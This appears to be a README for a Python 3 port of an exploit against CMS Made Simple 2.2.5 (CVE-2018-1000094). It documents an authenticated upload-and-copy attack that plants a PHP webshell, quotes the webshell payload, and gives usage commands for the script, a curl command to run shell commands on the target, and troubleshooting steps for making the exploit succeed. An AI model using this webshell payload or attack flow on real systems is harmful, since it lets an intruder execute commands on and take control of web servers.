# CVE-2018-1000094 — CMS Made Simple 2.2.5 Authenticated RCE

**Application:** CMS Made Simple 2.2.5
**Type:** Authenticated Remote Code Execution (FileManager upload + copy)
**Platform:** Linux / Windows
**EDB:** [44976](https://www.exploit-db.com/exploits/44976)
**Tested on:** Debian (Apache2 on HTTP/HTTPS)

## Vulnerability

The FileManager module allows authenticated admins to upload arbitrary files and copy them with a new name and extension. By uploading a `.txt` file containing PHP and copying it to `.php`, a webshell is planted in the uploads directory.

## Modifications from Original

| Field | Original | Fixed |
|-------|----------|-------|
| Language | Python 2 | Python 3 |
| Credentials | Hardcoded | `-u`/`-p` argparse flags |
| Target | Hardcoded URL | `-t` / `--path` argparse flags |
| SSL | Not handled | `verify=False` on all POST requests |
| CSRF param | `__c` | `_sk_` (varies by version/config) |
| Shell test | None | Auto curl `?cmd=id` at end |

## Attack Flow

1. `POST /admin/login.php` — authenticate, extract CSRF token from redirect header
2. `POST /admin/moduleinterface.php` (upload) — upload `cmsmsrce.txt` containing `<?php system($_GET['cmd']);?>`
3. `POST /admin/moduleinterface.php` (fileaction/copy) — copy `.txt` → `shell.php` in uploads root

## Usage

```bash
python3 CVE-2018-1000094.py -t <target-ip> -u <username> -p <password>
python3 CVE-2018-1000094.py -t <target-ip> -u <username> -p <password> -s shell2.php --path /<app-path>
```

## Verify Shell

```bash
curl -k http://<target>/<app-path>/uploads/shell.php?cmd=whoami
```

## Troubleshooting

**IndexError on CSRF parse:** The exploit splits the Location header on `_sk_=`. If the app returns `__c=` instead, change `csrf_param = "_sk_"` to `csrf_param = "__c"`.

**Copy returns 200 instead of 302:** `shell.php` already exists. Use `-s shell2.php` to specify a different name.
